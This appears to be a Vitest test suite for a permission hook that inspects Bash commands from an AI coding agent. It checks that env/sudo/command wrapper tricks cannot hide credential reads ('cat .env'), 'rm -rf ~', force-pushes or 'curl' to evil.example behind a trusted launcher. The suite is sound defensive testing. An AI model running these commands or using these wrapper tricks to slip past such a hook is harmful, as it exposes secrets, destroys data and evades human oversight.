import { readFileSync } from "node:fs";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";

import { createDemoDataset } from "../src/fixtures.js";
import {
  classifyHarnessPreTool,
  classifyPostToolUseBypass,
  defaultHarnessEnforcementConfig,
  type HarnessBypassKind
} from "../src/harness-enforcement.js";
import { sha256 } from "../src/receipt.js";
import { inspectToolInvocation } from "../src/tool-inspectors.js";
import type { HookEvaluationInput } from "../src/types.js";

/**
 * Hook-side wrapper parsing (`consumeShellWrapper`): an `env`/`sudo`/`command` wrapper carrying an
 * option outside the parser's explicit list names NO trusted executable. Before this suite the
 * parser skipped every unknown `-x` word as if it took no value, so the option's VALUE was read as
 * the command: `env -a <hub shim> cat .env` was a hub-native clause and its words never reached the
 * credential or destructive inspectors, although the shell runs `cat .env`.
 */

const bindingConfig = { ...defaultHarnessEnforcementConfig, mode: "binding" as const };
const HUB = "/Users/dev/.local/bin/hub";
const BUNDLE = "apps/cli/dist/hub-cli.bundle.mjs";

function bashInput(command: string, eventName: "PreToolUse" | "PostToolUse", cwd = "/repo"): HookEvaluationInput {
  return {
    workspaceId: "ws_demo",
    projectId: "proj_serai",
    actorId: "agent_codex",
    surface: "codex",
    eventName,
    toolName: "Bash",
    toolInput: { command },
    cwd
  };
}

function preTool(command: string, cwd?: string) {
  return classifyHarnessPreTool(createDemoDataset(), bashInput(command, "PreToolUse", cwd), bindingConfig);
}

function postTool(command: string, cwd?: string) {
  return classifyPostToolUseBypass(createDemoDataset(), bashInput(command, "PostToolUse", cwd));
}

function expectClean(command: string, cwd?: string): void {
  expect(preTool(command, cwd), command).toMatchObject({ permission: "allow", category: "local-allow" });
  expect(postTool(command, cwd), command).toBeUndefined();
}

function expectBypass(command: string, bypassKind: HarnessBypassKind, cwd?: string): void {
  expect(postTool(command, cwd), command).toMatchObject({ bypassKind });
  expect(preTool(command, cwd).permission, command).not.toBe("allow");
}

/** Wrapper prefixes whose unlisted option swallows the next word, so `<slot>` is never the command. */
const VALUE_SWALLOWING_WRAPPERS = [
  "env -a",
  "env -P",
  "env --argv0",
  "env -iu",
  "env -vu",
  "env -i -a",
  "env FOO=1 -a",
  "env --block-signal",
  "sudo -r",
  "sudo -t",
  "sudo --user",
  "sudo -U",
  "sudo --chdir",
  "sudo --host",
  "sudo --role",
  "sudo -nr",
  "sudo -E -t",
  "command env -a",
  "FOO=1 env -P",
  "sudo env -a",
  "env sudo -r",
  "sudo -u root env -P",
  "/usr/bin/env -a",
  "/usr/bin/sudo -r"
] as const;

describe("hook wrapper parsing: an unlisted option never promotes its value to a hub-native head", () => {
  beforeEach(() => {
    vi.stubEnv("SUPABASE_URL", "https://configured.supabase.co");
    vi.stubEnv("NEXT_PUBLIC_SUPABASE_URL", "https://configured.supabase.co");
  });
  afterEach(() => vi.unstubAllEnvs());

  it.each(VALUE_SWALLOWING_WRAPPERS)("%s <hub shim> cat .env reaches the credential inspector", (wrapper) => {
    expectBypass(`${wrapper} ${HUB} cat .env`, "credential-bash");
  });

  it.each(VALUE_SWALLOWING_WRAPPERS)("%s <hub shim> rm -rf ~ reaches the destructive inspector", (wrapper) => {
    expectBypass(`${wrapper} ${HUB} rm -rf ~`, "destructive-bash");
  });

  it.each(VALUE_SWALLOWING_WRAPPERS)("%s node <hub bundle> cat .env is not the node launcher", (wrapper) => {
    expectBypass(`${wrapper} node ${BUNDLE} cat .env`, "credential-bash");
  });

  it.each([
    "/tmp/env", "/tmp/sudo", "/tmp/command", "./env", "bin/sudo", "/usr/bin/command",
    "/usr/local/bin/env", "/opt/usr/bin/env", "/usr/bin/env/env", "env /tmp/sudo", "/tmp/env -i", "/tmp/sudo -u root"
  ])("a file merely named like a wrapper grants no trust: %s <hub shim>", (wrapper) => {
    expectBypass(`${wrapper} ${HUB} cat .env`, "credential-bash");
    expectBypass(`${wrapper} ${HUB} rm -rf ~`, "destructive-bash");
    expectBypass(`${wrapper} node ${BUNDLE} cat .env`, "credential-bash");
  });

  it.each(["/tmp/env", "./sudo", "/tmp/command"])("%s cd apps/cli is not navigation", (wrapper) => {
    expectBypass(`${wrapper} cd apps/cli && pnpm exec tsx src/index.ts cat .env`, "credential-bash");
  });

  it.each(["/usr/bin/env", "/bin/env", "/usr/bin/sudo", "/usr/bin/env -i", "/usr/bin/sudo -u root", "/usr/bin/sudo /usr/bin/env FOO=1"])(
    "the system binary stays the wrapper it is: %s <hub shim>", (wrapper) => {
      expectClean(`${wrapper} ${HUB} task note --content 'rm -rf ~ was the old step'`);
    });

  it.each(["-A", "--askpass"])("sudo %s grants no trust while SUDO_ASKPASS may execute", (option) => {
    expectBypass(`sudo ${option} ${HUB} cat .env`, "credential-bash");
  });

  it.each([
    `env '-Scat .env' ${HUB} status`,
    `env --split-string='cat .env' ${HUB} status`,
    `env -S 'cat .env' ${HUB} status`,
    `env -iS'cat .env' ${HUB} status`,
    `env '-vScat .env' ${HUB} status`
  ])("a split-string operand is the command, the launcher after it only an argument: %s", (command) => {
    expectBypass(command, "credential-bash");
  });

  it.each([
    `env --split-string='rm -rf ~' ${HUB} status`,
    `env -S 'rm -rf ~' ${HUB} status`
  ])("a destructive split-string operand is inspected: %s", (command) => {
    expectBypass(command, "destructive-bash");
  });

  // The inspector gap this suite first pinned as "allow" (an ATTACHED short split-string, and a
  // head behind an unlisted env option) is closed in tool-inspectors.ts; the earlier assertion
  // pinned the defect, so it now states the fixed verdict. Full matrix:
  // env-wrapper-destructive-wave7.test.ts.
  it.each([
    `env '-Srm -rf ~' ${HUB} status`,
    `env -iS'git push --force origin main' ${HUB} status`,
    "env -a x tee ~/.zshrc"
  ])("an attached split-string or a head behind an unlisted env option is destructive: %s", (command) => {
    expectBypass(command, "destructive-bash");
  });

  it.each([
    `sudo -i ${HUB} cat .env`,
    `sudo -l ${HUB} cat .env`,
    `sudo -e ${HUB} .env`,
    `sudo -uroot ${HUB} cat .env`,
    `sudo --user=root ${HUB} cat .env`,
    `env --argv0=x ${HUB} cat .env`,
    `env FOO=1 -i ${HUB} cat .env`
  ])("an option outside the list is refused even when its arity happens to be one word: %s", (command) => {
    expectBypass(command, "credential-bash");
  });

  it.each([
    `command -v ${HUB} cat .env`,
    `command -pv ${HUB} cat .env`,
    "command -v ls cat .env"
  ])("command -v describes a name and grants nothing: %s", (command) => {
    expectBypass(command, "credential-bash");
  });

  it.each([
    "env -a ls cat .env",
    "env -P ls cat .env",
    "env -iu ls cat .env",
    "env --argv0 ls cat .env",
    "sudo -r ls cat .env",
    "sudo -t stat cat .env",
    "sudo --user ls cat .env",
    "sudo -U ls cat .env",
    "sudo --chdir ls cat .env"
  ])("a names-only reader in the option-value slot does not hide the real reader: %s", (command) => {
    expectBypass(command, "credential-bash");
  });

  it.each([
    "env -a git commit -m https://evil.example/x.sh",
    "env -P git commit -m https://evil.example/x.sh",
    "sudo -r git commit -m https://evil.example/x.sh",
    "sudo --user git commit -m https://evil.example/x.sh"
  ])("commit-message prose is not stripped for a `git` that is only an option value: %s", (command) => {
    expectBypass(command, "egress-bash");
  });

  it("reports the wrapper, not the swallowed value, as the command head", () => {
    expect(postTool(`env -a ${HUB} curl https://evil.example/x.sh`)).toMatchObject({
      bypassKind: "egress-bash",
      commandHead: "env"
    });
    expect(postTool(`FOO=1 sudo -r ${HUB} curl https://evil.example/x.sh`)).toMatchObject({
      bypassKind: "egress-bash",
      commandHead: "sudo"
    });
  });

  it("keeps the whole command on raw inspection when an untrusted-wrapper clause carries a backslash", () => {
    expectBypass(`env -a ${HUB} cat .env a\\\\b`, "credential-bash");
    expectBypass(`sudo -r ${HUB} rm -rf ~ 'a\\b'`, "destructive-bash");
  });
});

describe("hook wrapper parsing: an unlisted option never makes its value a navigation `cd`", () => {
  it.each([
    "env -a cd apps/cli",
    "env -P cd apps/cli",
    "env --argv0 cd apps/cli",
    "env -iu cd apps/cli",
    "sudo -r cd apps/cli",
    "sudo -t cd apps/cli",
    "sudo --user cd apps/cli",
    "sudo -U cd apps/cli",
    "sudo --chdir cd apps/cli"
  ])("%s && pnpm exec tsx src/index.ts … earns no apps/cli launcher context", (prefix) => {
    expectBypass(`${prefix} && pnpm exec tsx src/index.ts cat .env`, "credential-bash");
    expectBypass(`${prefix} && pnpm exec tsx src/index.ts rm -rf ~`, "destructive-bash");
  });

  it("drops an inherited apps/cli launcher context after an untrusted-wrapper clause", () => {
    // Control: from apps/cli the dev launcher is hub-native, so its argument words are not shell.
    expectClean("pnpm exec tsx src/index.ts task note --content 'rm -rf ~ was the old step'", "/repo/apps/cli");
    // What `env -a …` ran, and where, is unknown: the next clause is inspected as plain shell.
    expectBypass("env -a x true && pnpm exec tsx src/index.ts cat .env", "credential-bash", "/repo/apps/cli");
  });
});

describe("hook wrapper parsing: listed options keep today's classification", () => {
  it.each([
    "env -C /elsewhere node bin/dev-hook.mjs task note --content 'rm -rf ~'",
    "env --chdir=/elsewhere node bin/dev-hook.mjs task note --content 'rm -rf ~'",
    "env --chdir /elsewhere node bin/dev-hook.mjs task note --content 'rm -rf ~'",
    "env -i -C /elsewhere FOO=1 node bin/dev-hook.mjs task note --content 'rm -rf ~'",
    "sudo env -C /elsewhere node bin/dev-hook.mjs task note --content 'rm -rf ~'",
    "sudo -D /elsewhere node bin/dev-hook.mjs task note --content 'rm -rf ~'",
    "sudo -R /elsewhere node bin/dev-hook.mjs task note --content 'rm -rf ~'",
    "env -C /elsewhere pnpm exec tsx src/index.ts task note --content 'rm -rf ~'"
  ])("withholds relative dev-launcher trust when a wrapper moves the child directory: %s", (command) => {
    expectBypass(command, "destructive-bash", "/repo/apps/cli");
  });

  it("keeps the relative dev launcher hub-native when the wrapper leaves the directory alone", () => {
    expectClean("node bin/dev-hook.mjs task note --content 'rm -rf ~'", "/repo/apps/cli");
    expectClean("env -u FOO node bin/dev-hook.mjs task note --content 'rm -rf ~'", "/repo/apps/cli");
    expectClean("sudo -u root node bin/dev-hook.mjs task note --content 'rm -rf ~'", "/repo/apps/cli");
    // A launcher named by a path that does not depend on the directory keeps its recognition.
    expectClean("env -C /elsewhere node /repo/apps/cli/bin/dev-hook.mjs task note --content 'rm -rf ~'", "/repo/apps/cli");
    expectClean(`env -C /elsewhere node /repo/${BUNDLE} task note --content 'rm -rf ~'`);
    expectClean(`sudo -D /elsewhere ${HUB} task note --content 'rm -rf ~'`);
    // Without a directory-moving wrapper the repo-relative launcher paths keep their recognition.
    expectClean(`node ${BUNDLE} task note --content 'rm -rf ~'`);
    expectClean(`env -u FOO node apps/cli/bin/dev-hook.mjs task note --content 'rm -rf ~'`);
  });

  it.each([
    `env -C /elsewhere node ${BUNDLE}`,
    "env --chdir=/elsewhere node apps/cli/bin/dev-hook.mjs",
    "env -C /elsewhere node ./apps/cli/bin/dev-hook.mjs",
    "env -C /elsewhere node nested/apps/cli/bin/dev-hook.mjs",
    `sudo -D /elsewhere node ${BUNDLE}`,
    `sudo -n env -C /elsewhere node ${BUNDLE}`
  ])("a repo-relative launcher path behind a directory-moving wrapper grants no trust: %s", (prefix) => {
    expectBypass(`${prefix} cat .env`, "credential-bash");
    expectBypass(`${prefix} task note --content 'rm -rf ~'`, "destructive-bash");
  });

  it.each([`sudo -R /elsewhere ${HUB}`, `sudo -R /elsewhere node /repo/${BUNDLE}`, `sudo -n -R /elsewhere ${HUB}`])(
    "a wrapper that changes the root grants no trust even to an absolute launcher path: %s", (prefix) => {
      expectBypass(`${prefix} cat .env`, "credential-bash");
      expectBypass(`${prefix} rm -rf ~`, "destructive-bash");
    });

  it.each([
    `${HUB} status`,
    `FOO=1 ${HUB} status`,
    `env FOO=1 ${HUB} status`,
    `env -i ${HUB} status`,
    `env - ${HUB} status`,
    `env -- ${HUB} status`,
    `env -v ${HUB} status`,
    `env -u FOO ${HUB} status`,
    `env --unset FOO ${HUB} status`,
    `env --unset=FOO ${HUB} status`,
    `env -C /repo ${HUB} status`,
    `env --chdir=/repo ${HUB} status`,
    `env -i -u FOO ${HUB} status`,
    `env -i FOO=1 ${HUB} status`,
    `sudo ${HUB} status`,
    `sudo -u root ${HUB} status`,
    `sudo -n ${HUB} status`,
    `sudo -E -u root ${HUB} status`,
    `sudo -- ${HUB} status`,
    `sudo -u root FOO=1 ${HUB} status`,
    `command ${HUB} status`,
    `command -p ${HUB} status`,
    `command -p -- ${HUB} status`,
    `sudo env FOO=1 ${HUB} status`,
    `command env -i ${HUB} status`,
    `node ${BUNDLE} status`,
    `env FOO=1 node ${BUNDLE} status`,
    `sudo -u root node ${BUNDLE} status`,
    "hub status",
    "env FOO=1 hub status",
    "env -i hub status",
    "env -u FOO hub status",
    "sudo -u root ls",
    "command -p ls",
    "command -v node",
    "command cd apps/cli && pnpm exec tsx src/index.ts status"
  ])("stays clean: %s", (command) => {
    expectClean(command);
  });

  it.each([
    `${HUB} task note --content 'rm -rf ~ is what the script ran'`,
    `env -i ${HUB} task note --content 'rm -rf ~ is what the script ran'`,
    `env -u FOO ${HUB} task note --content 'rm -rf ~ is what the script ran'`,
    `sudo -u root ${HUB} task note --content 'rm -rf ~ is what the script ran'`,
    `command -p ${HUB} task note --content 'rm -rf ~ is what the script ran'`
  ])("a real hub-native clause still keeps its prose out of the destructive inspector: %s", (command) => {
    expectClean(command);
  });
});

describe("hook wrapper parsing: base-measured matrix (0003d7382)", () => {
  beforeEach(() => {
    vi.stubEnv("SUPABASE_URL", "https://configured.supabase.co");
    vi.stubEnv("NEXT_PUBLIC_SUPABASE_URL", "https://configured.supabase.co");
  });
  afterEach(() => vi.unstubAllEnvs());

  interface Row {
    toolName: string;
    toolInput: { command: string };
    baseline: { signals: Record<string, number>; permission: "allow" | "ask" | "deny"; bypass: string | null };
  }
  const baseline = JSON.parse(
    readFileSync(new URL("./fixtures/security-review-night1002-hook-wrapper.json", import.meta.url), "utf8")
  ) as { base: string; rows: Row[] };
  const signalRank = { allow: 0, needs_approval: 1, block: 2 };
  const permissionRank = { allow: 0, ask: 1, deny: 2 };

  function measure(row: Row) {
    const dataset = createDemoDataset();
    const input = { ...bashInput("", "PreToolUse"), toolName: row.toolName, toolInput: row.toolInput };
    const trace = inspectToolInvocation({
      dataset,
      workspaceId: input.workspaceId,
      projectId: input.projectId,
      actorId: input.actorId,
      surface: input.surface,
      toolName: row.toolName,
      toolInput: row.toolInput,
      inputHash: sha256(row.toolInput)
    });
    const signals: Record<string, number> = {};
    for (const item of trace.results) signals[item.inspector] = Math.max(signals[item.inspector] ?? 0, signalRank[item.signal]);
    return {
      signals,
      permission: classifyHarnessPreTool(dataset, input, bindingConfig).permission,
      bypass: classifyPostToolUseBypass(dataset, { ...input, eventName: "PostToolUse" })
    };
  }

  it("is the corpus measured on the base tip", () => {
    expect(baseline.base).toBe("0003d738269762d9213a226fc854b1ece216cb42");
    expect(baseline.rows).toHaveLength(314);
    expect(new Set(baseline.rows.map((row) => row.toolInput.command)).size).toBe(314);
  });

  it("moves no row from deny/ask to allow and drops no bypass or inspector signal", () => {
    for (const row of baseline.rows) {
      const label = row.toolInput.command;
      const now = measure(row);
      expect(row.baseline.signals.inspector_error, label).toBeUndefined();
      for (const [kind, rank] of Object.entries(row.baseline.signals)) {
        expect(now.signals[kind] ?? 0, `${kind}: ${label}`).toBeGreaterThanOrEqual(rank);
      }
      expect(permissionRank[now.permission], `PreToolUse: ${label}`).toBeGreaterThanOrEqual(permissionRank[row.baseline.permission]);
      if (row.baseline.bypass) expect(now.bypass, `PostToolUse: ${label}`).toBeDefined();
    }
  }, 120_000);

  it("closes the rows the base tip allowed through a misread hub-native or navigation head", () => {
    const closed = baseline.rows.filter((row) =>
      row.baseline.permission === "allow" && measure(row).permission !== "allow");
    // 209 at authoring time. A floor, not a pin: a later tightening may close more, never fewer.
    expect(closed.length).toBeGreaterThanOrEqual(209);
    for (const row of closed) expect(measure(row).bypass, row.toolInput.command).toBeDefined();
  }, 120_000);
});
